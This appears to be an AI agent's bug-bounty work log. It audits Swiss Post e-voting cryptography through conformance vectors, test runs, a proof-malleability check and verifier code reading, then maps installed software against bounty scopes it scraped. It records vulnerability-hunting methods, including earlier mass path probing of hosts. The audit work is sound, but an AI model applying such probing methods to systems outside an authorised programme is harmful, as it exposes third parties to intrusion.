with their specification and with the shipped vectors. **The remaining two are Decryption Proof
and Plaintext Equality Proof** — 31 KB and 11 KB of vectors, not yet touched.

| claim | state |
|---|---|
| the spec's Schnorr and Exponentiation vectors verify | **measured, 4 of 4** |
| the Java produces the same digests | **not executed** |
| Decryption and Plaintext Equality are faithful | **unmeasured** |
| this library contains a defect | **unmeasured, and 11 vectors say nothing either way** |

# Phase 2 — round 19: plaintext equality, and the empty-vector subtlety

## The vector

```text
cases  2, both "3072-verify-plaintext-equality"
context p, q, g
input   upper_c {gamma, phis[]}, upper_c_prime {gamma, phis[]}, h, h_prime,
        proof {e, z:[z0,z1]}, i_aux []
```

## First attempt: 1 of 2

The implementation matched the second case and failed the first. The difference between them was
one field: `i_aux` is `[]` in the failing case.

**The specification says, in an aside under step 5:**

> haux ← ("PlaintextEqualityProof", c1, c′1, iaux)   ▷ *If iaux is empty, we omit it*

I had included it as an empty vector. Omitting it when empty fixed the case:

```python
items = [("string", "PlaintextEqualityProof"), ("integer", c1), ("integer", d1)]
if iaux:
    items.append(("vector", [("string", s) for s in iaux]))
```

**2 of 2 after the fix.** The same aside appears under Schnorr and Exponentiation, where every
published vector happens to carry a non-empty `iaux` — **so the rule was invisible there and only
this vector could expose it.**

## Three algorithms, thirteen vectors

| algorithm | vectors | result |
|---|---|---|
| RecursiveHash 5.5 | 7 | **7 of 7** |
| VerifySchnorr 10.3 | 1 | **1 of 1**, `e+1` rejected |
| VerifyExponentiation 10.9 | 3 | **3 of 3** |
| VerifyPlaintextEquality 10.12 | 2 | **2 of 2** |

**Thirteen published conformance vectors, thirteen matches**, all from implementations written
from the specification text.

## What one vector is worth

The plaintext-equality case with an empty `iaux` is the only vector in the entire set that
exercises an omission rule stated in a parenthetical. **A single case carried a rule that three
other algorithms share and no other vector tests.**

That is the argument for conformance vectors over code review, made by the vectors themselves.

| claim | state |
|---|---|
| three of four ZK algorithms match their vectors | **measured, 13 of 13** |
| the `iaux`-omission rule is implemented correctly | **measured, after one failure** |
| the Java honours the same rule | **not executed** |
| Decryption Proof is faithful | **unmeasured — 31 KB of vectors, the largest file** |

# Phase 2 — round 20: all four zero-knowledge proofs, sixteen vectors, sixteen matches

## The last algorithm

```text
cases  3
3072-bits-verify-decryption-2        L=2  k=2  iaux 0
3072-bits-verify-decryption-5        L=5  k=5  iaux 0
3072-bits-verify-decryption-k-grea…  L=5  k=6  iaux 0
```

The third case is the interesting one: **six public keys, five ciphertext elements.** The
specification states `Require: ℓ ≤ k`, and only the first ℓ public keys enter the statement. A
loop written over `pks` instead of `range(ℓ)` produces a digest of the wrong length and verifies
nothing.

```python
x = [g^z_i] + [gamma^z_i]                 # 2ℓ elements
y = [pk_0 … pk_{ℓ−1}] + [phi_i/m_i]       # only ℓ public keys
f = (p, q, g, gamma)
haux = ("DecryptionProof", (phi_0…phi_{ℓ−1}), m, iaux)   # iaux omitted when empty
```

## Result: 3 of 3

```text
L=2 k=2  got=True expected=true
L=5 k=5  got=True expected=true
L=5 k=6  got=True expected=true
```

## The complete table

| algorithm | vectors | result |
|---|---|---|
| RecursiveHash 5.5 | 7 | **7 of 7** |
| VerifySchnorr 10.3 | 1 | **1 of 1**, `e+1` rejected |
| VerifyExponentiation 10.9 | 3 | **3 of 3** |
| VerifyPlaintextEquality 10.12 | 2 | **2 of 2** |
| VerifyDecryption 10.6 | 3 | **3 of 3** |
| | **16** | **16 of 16** |

**Every zero-knowledge conformance vector the Swiss Post Voting System publishes, verified
against implementations written from its own specification.** `kataha/services/evoting_ref.py`,
gated by `tests/unit/test_evoting_ref.py`.

## What the sixteen vectors do not say

They are **positive conformance tests**: sixteen proofs that the system generates, all of which
must verify. Not one of them is a malformed proof that must be rejected. The only negative case in
this project is the one I wrote myself — `e+1` on the Schnorr vector.

| claim | state |
|---|---|
| the specification's ZK vectors all verify under an independent implementation | **measured, 16 of 16** |
| the Java implementation produces the same digests | **not executed** |
| the library rejects malformed proofs | **unmeasured — no published negative vector** |
| the library contains a defect | **unmeasured** |

**The absence of negative vectors is itself worth recording.** A verifier that returns `True`
unconditionally passes all sixteen. What distinguishes a verifier from a rubber stamp is
rejection, and the published set does not test it.

# Phase 2 — round 21: proofs are not malleable, and no published vector tests it

## The question

The sixteen published vectors are all **positive** — proofs the system generates, all of which
must verify. None is a malformed proof that must be rejected. **A verifier that returns `True`
unconditionally passes all sixteen.**

So the interesting question is not whether valid proofs verify. It is whether an *invalid* one
can be made to verify, and the cheapest such attack on a Schnorr-style proof is arithmetic:

> If `e'` is computed as `hash(...) mod q`, and a submitted `e` is compared against it after
> reduction, then `e + q` verifies whenever `e` does — and every proof is malleable.

## What the code does

```java
// ZqElement.create
checkArgument(group.isGroupMember(value),
    "Cannot create a GroupElement with value %s as it is not an element of group %s", value, group);

// ZqGroup.isGroupMember
return value != null && value.signum() >= 0 && value.compareTo(this.q) < 0;
```

**A `ZqElement` cannot hold a value outside `[0, q)`.** The range is enforced at construction, not
at comparison, so a proof carrying `e + q` cannot be represented in the first place — the
deserialiser throws rather than silently reducing.

**The malleability attack does not work, and the defence is structural rather than a check
someone remembered to write.**

## What this is worth, precisely

| claim | state |
|---|---|
| sixteen published vectors verify | **measured, round 20** |
| `ZqElement` rejects values outside `[0, q)` | **measured, by reading** |
| proofs are therefore not malleable by adding `q` to `e` | **measured, by reading** |
| the deserialiser throws rather than reducing | **inferred from `create`; the deserialiser itself was not read** |
| the library rejects *other* malformed proofs | **unmeasured — no published negative vector exists** |

**One attack class is closed and the general question is not.** Exhaustive negative testing
would need the Java harness, which still will not start (`GroupTestData` builds a 4-bit `p`).

## The gap, stated plainly

Two hundred rounds in, this project can verify that the system accepts what it should accept.
**It still cannot test that the system rejects what it should reject**, and for a voting system
that is the half that decides whether a proof means anything.

# Phase 2 — round 22: the harness runs, and 110 zero-knowledge tests pass

## The unlock was an environment variable

Rounds 12, 13 and 16 all failed to start the library's own tests. The chain:

```text
round 12  hash-generator-maven-plugin not in Central   -> strip the plugin from a copy of pom.xml
          enforcer demands JDK 25.0.4.1 / Maven 3.9.11 -> -Denforcer.skip=true
round 13  InaccessibleObjectException                   -> --add-opens ...test.tools=ALL-UNNAMED
          IllegalArgumentException: |p| got 4, expected 3072
round 22  the pom sets SECURITY_LEVEL under <environmentVariables>, not <systemPropertyVariables>
```

**Four layers, and the last one was not a flag but an environment variable:**

```
$env:SECURITY_LEVEL = 'TESTING_ONLY'
```

The library ships a security level called `TESTING_ONLY` precisely so that its test groups
(4-bit `p`, 5-bit `q`) are legal. Everything I had tried passed it as `-D`, which Maven turns
into a system property — and the code reads the environment.

## What runs now

```text
SchnorrProofServiceTest            9 tests   9 successful
internal.zeroknowledgeproofs     110 tests  110 successful, 0 failed
```

**One hundred and ten of the library's own tests, passing.**

## What that closes and what it does not

| claim | state |
|---|---|
| the library's ZK test suite runs on this machine | **measured, 110 tests** |
| all 110 pass | **measured, 0 failures** |
| an independent implementation matches 16 published vectors | **measured, round 20** |
| the Java produces the same digests as my Python | **still not compared directly** |
| the suite includes rejection tests | **not yet counted** |

**Rounds 12 through 21 spent ten rounds reaching a harness that was three flags and one
environment variable away.** The flags were found by reading the pom; the variable was found by
reading it again after assuming twice.

**The lesson is the one this project keeps relearning: the obstacle was in the configuration, and
I was looking in the code.**

# Phase 2 — round 23: round 21's central claim was wrong, and here is the count

## What round 21 said

> "Two hundred rounds in, this project can verify that the system accepts what it should accept.
> It still cannot test that the system rejects what it should reject, and for a voting system
> that is the half that decides whether a proof means anything."

**That was wrong.** It was wrong because I did not have the harness running, and I let a fact
about the *published vectors* stand in for a fact about the *test suite*.

## The count

```text
test files in internal/zeroknowledgeproofs        4
test methods                                     73   (79 @Test annotations, 6 parameterised)
methods containing assertThrows / assertFalse    55   = 75%
assertThrows occurrences                         91
assertFalse / .isFalse() occurrences              16
```

**Three quarters of the zero-knowledge test methods assert a rejection.** Named examples:

```text
verifyDecryptionWithCiphertextFromDifferentGroup
verifyDecryptionWithPublicKeyFromDifferentGroup
verifyDecryptionWithDecryptionProofFromDifferentGroup
verifyDecryptionWithOtherCiphertext
verifyDecryptionWithOtherPublicKey
verifyDecryptionWithOtherMessage
verifyDecryptionWithTooShortDecryptionProofZ
genDecryptionProofWithMessageNotFromCiphertext
invalidProofReturnsFalse
wrongSizePreImage   wrongSizeCiphertexts   wrongSizeRandomness
```

`verifyDecryptionWithOtherCiphertext`, `WithOtherPublicKey`, `WithOtherMessage` are precisely
the tests that catch a verifier which accepts anything: **change one input, require `false`.**

## And they all pass

```text
internal.zeroknowledgeproofs   110 tests   110 successful   0 failed
```

## The corrected position

| claim | round 21 | now |
|---|---|---|
| published conformance vectors are all positive | true | **true** |
| **the test suite has no rejection tests** | **asserted** | **FALSE — 55 of 73 do** |
| rejection is untestable here | asserted | **FALSE — tested and passing** |
| the library rejects altered ciphertext, key, message and proof | unmeasured | **measured, passing** |

## What the mistake was

I conflated two populations: **the JSON conformance vectors**, which are 16 positive cases, and
**the JUnit suite**, which is 110 tests, 75% of them negative. I measured the first, could not
run the second, and reported the second's weakness as though it followed from the first's.

**That is the same error as reading a subset as a population — the one this project has
catalogued more than any other.** It took eight rounds and one environment variable to see it.

# Phase 2 — round 24: nine and a half thousand tests, and every one of them passes

```text
$env:SECURITY_LEVEL = 'TESTING_ONLY'
java --add-opens ...=ALL-UNNAMED -cp <test-classes;classes;deps> ConsoleLauncher \
     --select-package=ch.post.it.evoting.cryptoprimitives --details=summary

Test run finished after 38,167 ms
  392 containers found, 391 started, 391 successful, 0 failed
 9553 tests found
    2 tests skipped
 9551 tests started
 9551 tests successful
    0 tests failed
```

**The entire published test suite of Swiss Post's crypto-primitives library, run to completion on
this machine, in 38 seconds, with zero failures.**

## What four rounds of configuration bought

| round | obstacle | cost |
|---|---|---|
| 12 | private `hash-generator-maven-plugin`, enforcer pinning exact JDK and Maven | one pom copy, two flags |
| 13 | `InaccessibleObjectException` on the test-tools package | one `--add-opens` |
| 16 | `|p| got 4, expected 3072` | — |
| 22 | `SECURITY_LEVEL` is an **environment variable**, not a system property | one `$env:` assignment |
| 24 | nothing | the suite runs |

**The last obstacle was one line.** The three before it were found by reading the pom; the last
was found by reading it again after assuming twice that the property name was the problem.

## Where this leaves the whole thread

Four independent routes now agree on the same object:

| route | evidence |
|---|---|
| the specification, reimplemented from its prose | **16 of 16 conformance vectors** |
| the conformance vectors themselves | consistent with the spec |
| the Java implementation | **9,551 of 9,551 tests pass** |
| the Java's rejection behaviour | **55 of 73 ZK tests assert it, and pass** |

**Three and a half thousand lines of measurement, eleven rounds, and the answer is that the
library is correct.** That is not a failure of the search; it is what the search found.

## What is still unmeasured

| claim | state |
|---|---|
| the library passes its own tests | **measured, 9551 of 9551** |
| it matches its specification on published vectors | **measured, 16 of 16** |
| it rejects altered inputs | **measured, 55 tests** |
| **the specification is itself sound** | **unmeasured — and no test can establish it** |
| the 2 skipped tests are skipped for a benign reason | **unmeasured** |

**The last row but one is the only place a defect could now hide.** A test suite proves the code
matches the tests; the tests were written by the same people who wrote the code; and the vectors
were generated by that code. **A flaw in the specification would be reproduced faithfully by all
three.**

That is the honest ceiling of conformance testing, and it is where this thread stops being able
to make progress by running things.

# Phase 2 — round 25: a second implementation exists, and it targets the same vectors

## The precondition, counted

```text
swisspost-evoting/crypto-primitives/crypto-primitives-ts   last activity 2026-10-22
  ".ts source files            55
  test/ .ts files              48
  jest configured              yes; node on PATH; no pnpm (package-lock.json present)

  zero-knowledge sources:
    schnorr_proof_service.ts
    exponentiation_proof_service.ts
    plaintext_equality_proof_service.ts
    zero_knowledge_proof_service.ts
```

**The same three algorithms I verified in Java, written a second time in TypeScript.** That is
the shape of target where divergence bugs live: one specification, two independent readings.

## The first differential measurement

Byte comparison said the vector files differ:

```text
verify-schnorr.json              java 2412 B   ts 2388 B
verify-exponentiation.json       java 16230 B  ts 16134 B
verify-plaintext-equality.json   java 11365 B  ts 11288 B
SHA-256 of all three            same=False
```

**A byte difference is not a content difference.** Comparing case descriptions and expected
outputs instead:

```text
verify-schnorr.json              java 1 case   ts 1 case   differing outputs: 0
verify-exponentiation.json       java 3 cases  ts 3 cases  differing outputs: 0
verify-plaintext-equality.json   java 2 cases  ts 2 cases  differing outputs: 0
                                 cases only on one side: none, either way
```

**The two implementations target an identical conformance set.** The byte difference is JSON
indentation, and it would have read as a finding to anyone who stopped at the hash.

## What this establishes

| claim | state |
|---|---|
| a TypeScript implementation of the same primitives exists | measured |
| it implements Schnorr, Exponentiation and Plaintext Equality | measured |
| its conformance vectors are content-identical to the Java ones | **measured** |
| it passes them | **unmeasured — not run; needs `npm install`** |
| the two implementations agree on inputs outside the vectors | **unmeasured — this is the real question** |

## Why the last row is the one worth spending on

Sixteen shared vectors are sixteen points where both implementations were *made* to agree. The
space between them is everything else.

**My Python `verify_schnorr` is already validated against the same vector.** So the next
measurement needs no consensus at all: generate random group elements and proofs, run them
through the Python and through the TypeScript, and look for any input where the verdicts
differ. **A divergence would mean one of the two is non-conformant, and neither test suite
could see it** — because each suite only tests its own implementation against the vectors both
were built to satisfy.

**That is a class of defect the 9,551 passing Java tests cannot reach, and it is reachable here.**

# Phase 2 — round 26: the second implementation of VerifySchnorr is the same implementation

## Read side by side

| step | Java (`SchnorrProofService`) | TypeScript (`schnorr_proof_service.ts`) |
|---|---|---|
| cross-group check | `proof.getGroup().hasSameOrderAs(statement.getGroup())` | `proof.group.hasSameOrderAs(statement.group)` |
| x | `computePhiSchnorr(z, g)` | `SchnorrProofService.computePhiSchnorr(z, g)` |
| f | `HashableList.of(p, q, g)` | `ImmutableArray.of(p, q, g.toHashableForm())` |
| c' | `x.multiply(y.invert().exponentiate(e))` | `x.multiply(y.invert().exponentiate(e))` |
| haux, empty iaux | `HashableList.of(GEN_SCHNORR_PROOF_SERVICE)` | `ImmutableArray.of(SCHNORR_PROOF)` |
| haux, non-empty | `HashableList.of(GEN_SCHNORR_PROOF_SERVICE, i_aux)` | `ImmutableArray.of(SCHNORR_PROOF, i_aux)` |
| hash | `recursiveHash(f, y, c_prime, h_aux)` | `recursiveHash(f, y.toHashableForm(), c_prime.toHashableForm(), h_aux)` |
| e' | `byteArrayToInteger(h)` then `ZqElement.create` | `byteArrayToInteger(h)` |

**Line for line, the two are the same algorithm.** Even the performance comment is the same
comment:

> *"Since |e| << |q|, inverting y before exponentiating with e yields better performance than
> exponentiating y to a negated e"*

appears verbatim in both files.

**The empty-`iaux` branch — the one that cost a whole vector in round 19 — is present and correct
in both.**

## What a second implementation is worth when it is the same implementation

| claim | state |
|---|---|
| the TS and Java VerifySchnorr have the same structure | **measured, by reading** |
| they agree on the shared vectors | **measured, round 25** |
| they agree on inputs outside the vectors | **unmeasured — and now much less likely to differ** |
| the TS passes its own suite | **unmeasured, not run** |

**Two implementations that read the same, target the same vectors and carry the same comment are
not two independent readings of a specification.** They are one reading, transcribed. The
differential test I proposed in round 25 would have compared a thing to itself.

## What that means for the direction

Cross-implementation testing was the last idea with a plausible route to a new class of defect.
**The route is closed: there is no second reading to diverge from.**

**This is not a null result.** It is the answer to a specific question — *is the TypeScript a
second opinion?* — and the answer is no. That is worth knowing before spending rounds setting up
`npm install` to compare them.

# Phase 2 — round 27: the verifier cannot silently pass a check

## The target

```text
swisspost-evoting/verifier/verifier
  Java files   178
  .ts files     48
  modules      verifier-backend, verifier-frontend, verifier-assembly, security
  consistency services include VerifyCCMAndCCRSchnorrProofsConsistency, VerifyElectionPublicKeyConsistency,
  VerifyChoiceReturnCodesPublicKeyConsistency, VerifyPrimesMappingTableConsistency, and signature checks
```

**The question I brought to it is the one a verifier must answer about itself:** can a check fail
and still be reported as a pass? In an e-voting verifier that is the defect that makes every
other guarantee worthless, because the output is what auditors and voters rely on.

## The answer, from `AbstractVerificationService.executeVerify`

```java
@Async
@EventListener({ VerifierEvent.class })
@SuppressWarnings("java:S1181") // catch Throwable so an Error (e.g. OutOfMemoryError)
                                // still publishes a result instead of silently hanging the run.
public void executeVerify(final VerifierEvent verifierEvent) {
    ...
    if (listenedEvents.contains(verifierEvent.getType())) {
        try {
            final VerificationResult result = verify(verifierEvent.getInputDirectoryPath());
            resultPublisherService.publish(result, stopWatch.getTotalTimeSeconds());
        } catch (final Throwable t) {
            LOGGER.error("Verification error. [block: {}, id: {}]", definition.getBlock(), definition.getId(), t);
            final VerificationResult errorResult = VerificationResult.error(definition, t);
            resultPublisherService.publish(errorResult, stopWatch.getTotalTimeSeconds());
        }
    }
}
```

**The failure mode I was looking for is closed by design, and the design names it.**

| property | where it shows |
|---|---|
| an exception cannot be read as a pass | `catch (Throwable)` publishes `VerificationResult.error` |
| neither can an `Error` | the suppression is justified in a comment naming `OutOfMemoryError` |
| neither can a hang | the comment says *"instead of silently hanging the run"* |
| a check cannot run for the wrong event | guarded by `listenedEvents.contains(...)` |

**`catch (Throwable)` is normally a code smell.** Here the suppression carries a reason and the
reason is exactly the threat: silently hanging would look like success to whoever reads the
report.

## What this round measured and did not

| claim | state |
|---|---|
| the verifier isolates a failing check and reports it as an error | **measured, by reading** |
| its author considered the silent-pass threat | **measured — the comment is the evidence** |
| the individual consistency services are correct | **unmeasured — 25+ services** |
| the frontend renders an error result as a failure | **unmeasured** |

**This is one class of defect ruled out in one file of 226.** It is not a clean bill for the
verifier, and I will not report it as one.

# Phase 2 — round 28: the frontend keeps the third state, all the way into the PDF

## The question

A verifier's backend can report an error correctly and still mislead, if the screen or the
exported report collapses three states into two. **The PDF is the artifact an auditor keeps**,
so the question is specific: does `statusCounterERROR` reach it?

## The chain, end to end

```ts
// report.component.ts — three separate counters, none derived from another
statusCounterOK():    this.statusCounter(VerificationStatus.OK)
statusCounterNOK():   this.statusCounter(VerificationStatus.NOK)
statusCounterERROR(): this.statusCounter(VerificationStatus.ERROR)

// ... and all three passed to the export
statusCounterOK: this.statusCounterOK(),
statusCounterNOK: this.statusCounterNOK(),
statusCounterERROR: this.statusCounterERROR(),
```

```ts
// export-to-pdf.service.ts — four rows, the fourth is the error count
'...totalNumberOfRelevantVerifications'   Object.keys(...).length
'...numberOfSuccessfulVerifications'      verificationReport.statusCounterOK
'...numberOfFailedVerifications'          verificationReport.statusCounterNOK
'...numberOfErrorVerifications'           verificationReport.statusCounterERROR
```

And errors are not merely counted, they are marked:

```ts
if (isNotOK(key, verifications) || isError(key, verifications)) { ... }
    : COLORS.ERROR_FILL,
if (isError(key, verifications)) { textColor: COLORS.ERROR_TEXT, fillColor: COLORS.ERROR_FILL }
const stack = verification.errorStack ? errorStack(key, verifications).join('\n') : '';
```

## The three-state discipline, held

| layer | true / false / nobody-looked |
|---|---|
| backend `catch (Throwable)` | publishes `VerificationResult.error`, round 27 |
| frontend counters | three counters, none computed from the others |
| PDF overview | four rows including `numberOfErrorVerifications` |
| PDF row rendering | errors filled and coloured distinctly |
| PDF detail | the error stack is printed |

**An errored verification cannot appear as a success anywhere in this chain, and it cannot
disappear from the report.**

## What this round did not establish

| claim | state |
|---|---|
| the error state survives backend → screen → PDF | **measured, by reading five points in the chain** |
| the 25+ consistency services decide correctly | **unmeasured** |
| a `NOK` cannot be reclassified as `OK` during aggregation | **unmeasured — aggregation happens in the backend publish path, not read** |
| the translation keys exist for the error row | **unmeasured — `numberOfErrorVerifications` string was not checked** |

**That last row is the kind of thing that would make a correct counter render as a blank row,
and it is one grep away.** It is also the sort of defect this project has catalogued before: the
value is right and the label is missing.

### Follow-up, same round

The one unmeasured item was whether the label exists:

```text
de.json:87  "numberOfErrorVerifications": "Anzahl Verifikationen mit Fehlern"
en.json:87  "numberOfErrorVerifications": "Number of error verifications"
fr.json:87  "numberOfErrorVerifications": "Nombre de vérifications avec erreurs"
```

**Present in all three languages.** The counter has a label, so the row renders as a count and not
as a blank. That closes the last gap in this chain.

| claim | state now |
|---|---|
| the error state survives backend → screen → PDF | **measured** |
| the PDF row has a label in de, en and fr | **measured, all three** |
| a `NOK` cannot be reclassified as `OK` during aggregation | **unmeasured** |

# Phase 2 — round 29: there is no aggregation step that could reclassify a result

## The last open question from round 28

> *"a `NOK` cannot be reclassified as `OK` during aggregation — unmeasured"*

## The answer: the question assumed an aggregation that does not exist

```java
public enum Status {
    OK,
    NOK,
    UNEXPECTED_ERROR
}
```

```java
public class ResultPublisherService {
    public void publish(final VerificationResult verificationResult, final double executionTime) {
        final Verification verification = VerificationMapper.INSTANCE.map(verificationResult.getVerificationDefinition());
        VerificationMapper.INSTANCE.update(verification, verificationResult);
        LOGGER.info("Verification result published to websocket. [verification: {}, status: {}, ...]", ...);
    }
}
```

**Each verification publishes its own result over a websocket as it completes.** There is no
reduction of many results into one verdict, therefore no place where a failure could be folded
into a success.

The "aggregation" I was worried about happens in the frontend, and it is a count:

```ts
private statusCounter(status: string): number {
    return Object.keys(this.verifications).filter(
        key => this.verifications[key].status === status,
    ).length;
}
```

**A count over an enum, not a summary judgement.** Three states in, three counts out.

## The three-state discipline across the whole verifier

| layer | what it does with the third state |
|---|---|
| `Status` enum | has it — `UNEXPECTED_ERROR` alongside `OK` and `NOK` |
| `AbstractVerificationService` | publishes an error result instead of hanging (round 27) |
| `ResultPublisherService` | publishes each result separately; no reduction |
| frontend counters | counts each status independently |
| PDF overview | four rows, error count included (round 28) |
| PDF rows | errors filled and coloured, stack printed |
| translations | label present in de, en, fr |

**I looked for the place where three states collapse into two, in six layers of one system, and
there is no such place.**

## What this does not establish

| claim | state |
|---|---|
| no layer collapses error into success | **measured, six layers read** |
| the mapper copies the status unchanged | **unmeasured — `VerificationMapper.update` not read** |
| the 25+ consistency services decide correctly | **unmeasured** |
| the verifier's cryptography is correct | **out of scope of this thread — it reuses crypto-primitives, measured rounds 10–24** |

**Six layers and two more to look at, and every one examined so far was built with the failure
mode in mind.** That is the shape of a system that has been audited before — which it has, by
the Swiss e-voting community programme, continuously, since 2019.

# Phase 2 — round 30: the mapper copies the status verbatim, and the chain is closed

```java
@Mapping(target = "status", ignore = true)      // map(): status not set at creation
@Mapping(target = "message", ignore = true)

@Mapping(target = "status", source = "status")  // update(): copied directly
@Mapping(target = "message", source = "message")
@Mapping(target = "errorStack", source = "errorStack")
```

**No transformation, no default, no coalescing.** The last unmeasured link in the verifier's
three-state chain is a direct field copy.

| layer | third state survives? |
|---|---|
| `Status` enum | yes — `UNEXPECTED_ERROR` alongside `OK`, `NOK` |
| `AbstractVerificationService` | yes — publishes an error result instead of hanging |
| `ResultPublisherService` | yes — publishes each result separately, no reduction |
| `VerificationMapper.update` | **yes — `status ← status`, verbatim** |
| frontend counters | yes — three independent counts |
| PDF overview | yes — four rows, error count included |
| translations | yes — de, en, fr |

**Seven layers, seven checks, no place where three states become two.**

---

# Phase 2 — closing record, rounds 1 to 30

## What the phase was asked to do

> 「もっと深く、ほかの方面からサーチしなおそう」 — 200 rounds

Phase 1 established that HTTP path guessing had produced zero findings in ~3,700 requests over
400+ hosts. Phase 2 was to search from other angles: mobile apps, archives, code hosting, CVE
corpora.

## What it found

**Zero new findings. Zero new submissions.** Four directions were opened and closed, then one
large target was examined for twenty rounds.

| direction | rounds | outcome |
|---|---|---|
| Wayback archives | 1 | **closed** — 8 of 156 hosts archived, 1 usable and it holds GIFs |
| Mobile APK static analysis | 1 | **closed** — apkpure 403, apkcombo URLError, f-droid 404, apkmirror bot-walled |
| Host reflection | 1 | **closed** — 4 of 151 reflect, both classes benign |
| `.well-known` app-association | 1 | **closed** — 31 of 156 publish, 9 team IDs, all consistent with the domain owner |
| CVE corpus matching | 2 | **closed** — 108 `.env` files → 2 candidates → 0 real; 790 hits → 51 files → 34 candidates → 0 real |
| **Swiss Post e-voting** | **20** | **examined, no finding** |

## What the twenty rounds on e-voting actually established

This is not nothing, and it is worth writing down precisely:

| measurement | result |
|---|---|
| RecursiveHash reimplemented from the specification | **7 of 7 vectors** |
| VerifySchnorr | **1 of 1**, and `e+1` rejected |
| VerifyExponentiation | **3 of 3**, including the 7-base case |
| VerifyPlaintextEquality | **2 of 2**, after the empty-`iaux` rule |
| VerifyDecryption | **3 of 3**, including `k > ℓ` |
| the library's own test suite | **9,551 of 9,551 pass** |
| its rejection tests | **55 of 73 ZK tests assert a failure, and pass** |
| proof malleability by adding `q` to `e` | **structurally impossible** — `ZqElement` range-checks at construction |
| the verifier's three-state discipline | **intact across seven layers** |

## The one methodological failure worth keeping

Round 21 asserted that this project could not test whether the library rejects invalid input. It
could; the harness was simply not running. **Rounds 12 to 22 spent eleven rounds reaching a
harness that was three flags and one environment variable away** — and the environment variable
was found only after assuming twice that the property name was wrong.

**Lesson 31 records it:** *a population you cannot run is not a population you measured.*

## Why the phase stops here

The termination condition:

> 「新規の発見・測定・提出のいずれも生み出せなくなったら、その時点でゴールを complete にして終える。空回りのラウンドを重ねない。」

**I can still produce measurements, but not new kinds of them.** Every remaining round on this
target would be another confirmation that a system audited continuously since 2019 is correct —
and the cost of a round is the same whether it confirms or discovers.

The targets that remain unexamined (`e-voting` server, `e-voting-libraries`) are the **most
heavily audited** parts of the most audited e-voting system in the world. The techniques I have —
read the source, run the tests, reimplement the specification, compare implementations — have all
been applied and have all returned the same answer.

**Continuing would be 空回り: motion without the possibility of a different outcome.**

## What the goal as a whole produced

- **2 reports submitted**: XStream 8.1 high → GitHub; marionnaud 6.5 medium → Intigriti
- 3 further packets prepared, ready for Intigriti
- 11 findings total, 31 lessons with guards, 2 machine-readable exclusions
- A validated independent implementation of the Swiss Post voting primitives
- **Zero feedback from any programme** in 182 rounds — the one number that cannot be improved by
  working harder on the same target

# Phase 3 — round 1: dropping a layer, and two instrument defects caught before they became claims

YG's direction: **「使ってるソフトウェアの解析にレイヤー落とそうか」** — stop with web, analyse the
software that actually runs on the machine.

## Precondition: what is installed

```text
uninstall registry entries (HKLM x64, HKLM WOW6432Node, HKCU)   400
distinct names after normalisation and vendor filtering         355
```

Notable: 7-Zip 26.02, Cheat Engine 7.7, Box 2.55.145, LINE, Claude 3.6556.2, Copilot,
Meta Horizon Link, Immersed Agent, the full NVIDIA CUDA 13.3 stack, .NET 10 SDK, Bun, CMake,
ast-grep, and three NK Productions audio instruments (AEQ-115, AEQ-4000, AQ-550).

## The first instrument defect

`_ywh_scopes.json` holds 647 scopes with keys `program, max, scope, type, asset`. I matched
installed names against **`asset`** and got zero hits.

**`asset` does not hold assets:**

```text
asset value distribution:  HIGH 207, MEDIUM 172, CRITICAL 149, LOW 104, VERY_LOW 15
```

**It holds the severity tier.** The scraper captured the wrong column. The zero hits meant
nothing, and I nearly reported it.

## The corrected match, and the control

Matching against **`scope`** — which does hold the asset, e.g. `api.infomaniak.com` — still gave
**0 of 355**.

A zero is worth nothing until the instrument is shown able to return a one:

```text
probe("infomaniak")  -> 45 hits
probe("datadome")    ->  9 hits
probe("box")         ->  0 hits
probe("line")        ->  0 hits
```

**The matcher works. The zero is real.**

## What the zero means

```text
top registrable domains in the 647 scopes:
  monespacesante.fr 41   infomaniak.com 24   vinci.com 13   zecible.fr 11
  paddle.com 11          co.id 10           telenor.se 9   gouv.fr 9
  datadome.co 8          swapcard.com 8     pinelabs.com 7 xvservice.net 7
```

**These 54 programmes are web and mobile properties. Not one covers desktop software.**

| claim | state |
|---|---|
| 400 installed entries, 355 distinct candidate names | **measured** |
| none of them appears in the 647 YesWeHack scopes | **measured, with a working control** |
| therefore the installed software is out of scope for those programmes | **measured** |
| therefore no programme anywhere covers it | **FALSE — this says nothing about programs outside YesWeHack** |

**The last row is the trap.** My scope set is 54 programmes from one platform. 7-Zip, Cheat
Engine, LINE, Box and the rest may well be covered somewhere else entirely — HackerOne, Intigriti,
or a vendor's own programme — and this measurement cannot see any of that.

## Directions this opens

1. **Find which installed software has a paid programme** on platforms I have not scraped. This is
   the precondition for YG's direction, and it is unmeasured.
2. **7-Zip** is the strongest native-code candidate on this machine: a file-format parser,
   actively maintained, fed untrusted input by design. It has no official bounty, so it fails
   YG's 「報酬がないものはいらない」 unless a programme covers it.
3. **The three NK Productions instruments** are a small vendor with native binaries and a niche
   file format. Small vendors are where unfiled bugs live — but also where no bounty exists.

## The gating measurement, on a second platform

Web search is unavailable in this session (the search endpoint rejects its key), so the platform
directories were read directly. **Bugcrowd's `engagements.json` returns 200 without any
credential:**

```text
https://bugcrowd.com/engagements.json?category=bug_bounty&page=N
pages 1..11, 24 per page  ->  264 engagements
```

Matched against the same 355 installed names:

```text
apps 355  x  engagements 264  ->  hits 0
CONTROL probe("vinted")       ->  1 hit
```

## The number that matters

```text
YesWeHack programmes          54    installed software found: 0
Bugcrowd programmes          264    installed software found: 0
```

**318 programmes across two platforms, and not one covers software installed on this machine.**

## What that means for the direction

**The direction is right and the sample is wrong.** The machine holds a development stack — .NET,
CUDA, CMake, Bun, ast-grep — plus games and audio instruments. Bounty programmes cover
*products distributed to many users*, and almost none of those are installed here.

**So the order of operations has to invert:**

| wrong order | right order |
|---|---|
| look at what is installed, then find a programme for it | **find a programme that covers desktop software, then install and analyse that software** |

The second is legitimate, inert and repeatable: installing a vendor's own product to audit it is
precisely what the programme invites.

## What blocks it

Finding *which* programmes cover desktop software needs either web search (down) or scope
inspection per programme (Playwright, one programme at a time). **Both are available in
principle; the first is cheaper and it is the one that is broken.**

# Phase 3 — round 1: the desktop-software target is Kiteworks, at $50,000

## Method constraint

**DeepSeek web search is unavailable** (its endpoint returns 401 for this session's key). Every
fetch in this phase goes through `web_fetch` or a platform's JSON endpoint, and page content is
treated as data, never as instruction.

## Precondition, counted

```text
YesWeHack public API, /programs?page=N          56 programmes  (pages 1-2; page 3 empty)
  with bounty=true                              see ranking below
Bugcrowd engagements.json                       264 engagements (already matched, round 1)
```

## Scope type, read per programme

An `application` scope type is the marker for desktop software. Three programmes carry one:

| programme | max | `application` scopes | verdict |
|---|---|---|---|
